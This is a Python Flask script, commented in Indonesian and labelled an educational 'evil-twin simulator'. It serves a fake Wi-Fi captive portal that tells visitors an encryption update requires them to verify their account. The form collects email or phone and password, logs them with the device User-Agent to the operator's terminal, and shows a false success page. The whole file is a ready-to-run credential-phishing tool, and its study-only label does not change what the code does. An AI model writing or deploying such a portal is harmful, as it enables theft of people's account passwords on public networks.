import os
from flask import Flask, render_template_string, request

app = Flask(__name__)

# Banner ASCII untuk estetika terminal saat script dijalankan
def print_banner():
    # Membersihkan layar terminal (cls untuk windows, clear untuk linux/termux)
    os.system('cls' if os.name == 'nt' else 'clear')
    
    banner = """
==================================================
  ______       _ _   _______      _       
 |  ____|     (_) | |__   __|    (_)      
 | |__  __   ___| |    | |__      _ _ __  
 |  __| \ \ / / | |    | \ \ \ /\ / / '_ \ 
 | |____ \ V /| | |    | |\ \ V  V /| | | |
 |______| \_/ |_|_|    |_| \_\_/\_/ |_| |_|
                                           
        [ LITE EVIL-TWIN SIMULATOR ]
==================================================
 [+] Author     : sdev
 [+] Category   : Educational Purpose / Study Only
 [+] Status     : Server Active
--------------------------------------------------
"""
    print(banner)

# Halaman HTML Captive Portal Palsu untuk simulasi
HTML_TEMPLATE = """
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Wi-Fi ID - Verifikasi Jaringan</title>
    <style>
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background-color: #f0f2f5; text-align: center; padding: 40px 15px; margin: 0; }
        .login-box { background: white; padding: 35px 25px; border-radius: 12px; box-shadow: 0px 4px 15px rgba(0,0,0,0.08); max-width: 360px; margin: 0 auto; box-sizing: border-box; }
        h2 { color: #1a73e8; margin-top: 0; font-size: 24px; }
        p { color: #5f6368; font-size: 14px; line-height: 1.5; margin-bottom: 25px; }
        .input-group { text-align: left; margin-bottom: 15px; }
        label { display: block; font-size: 13px; color: #3c4043; margin-bottom: 5px; font-weight: 500; }
        input[type="text"], input[type="password"] { width: 100%; padding: 12px; border: 1px solid #dadce0; border-radius: 6px; box-sizing: border-box; font-size: 14px; }
        input[type="submit"] { background-color: #1a73e8; color: white; padding: 12px; border: none; width: 100%; border-radius: 6px; cursor: pointer; font-size: 15px; font-weight: bold; margin-top: 10px; }
        .footer { margin-top: 30px; font-size: 11px; color: #9aa0a6; }
    </style>
</head>
<body>
    <div class="login-box">
        <h2>Sistem Keamanan Wi-Fi</h2>
        <p>Jaringan mendeteksi adanya pembaruan enkripsi. Silakan verifikasi akun untuk memulihkan akses internet penuh Anda.</p>
        <form action="/login" method="post">
            <div class="input-group">
                <label>Email atau Nomor Telepon</label>
                <input type="text" name="username" placeholder="contoh@email.com" required autocomplete="off">
            </div>
            <div class="input-group">
                <label>Kata Sandi</label>
                <input type="password" name="password" placeholder="Masukkan kata sandi Anda" required>
            </div>
            <input type="submit" value="Verifikasi & Sambungkan">
        </form>
        <div class="footer">© 2026 Network Security System. All rights reserved.</div>
    </div>
</body>
</html>
"""

@app.route('/')
def home():
    return render_template_string(HTML_TEMPLATE)

@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('username')
    password = request.form.get('password')
    user_agent = request.headers.get('User-Agent')
    
    # Mencatat data simulasi yang masuk ke terminal penguji
    print(f"\n[!] DATA INPUT MASUK [!]")
    print(f"[-] Target Input : {username}")
    print(f"[-] Password Input: {password}")
    print(f"[-] Device Info   : {user_agent}")
    print(f"{'-'*50}")
    
    return """
    <body style="font-family:sans-serif; text-align:center; padding-top:50px; background-color:#f4f4f4;">
        <div style="background:white; display:inline-block; padding:30px; border-radius:8px; box-shadow:0 2px 10px rgba(0,0,0,0.1);">
            <h2 style="color:#28a745;">Verifikasi Berhasil!</h2>
            <p style="color:#555;">Konfigurasi IP sedang diperbarui otomatis.<br>Akses internet akan kembali normal.</p>
        </div>
    </body>
    """

if __name__ == '__main__':
    print_banner()
    
    # IP di-set manual sesuai permintaanmu
    target_ip = "192.168.1.1"
    
    print(f" [*] Local Link  : http://127.0.0.1:8080")
    print(f" [*] Gateway Link: http://{target_ip}:8080")
    print(f"{'='*50}\n[+] Menunggu interaksi simulasi...")
    
    # Menggunakan host='0.0.0.0' agar server Flask mau menerima request 
    # dari IP manapun yang terhubung ke interface Termux/Ubuntu kamu.
    app.run(host='0.0.0.0', port=8080, debug=False)
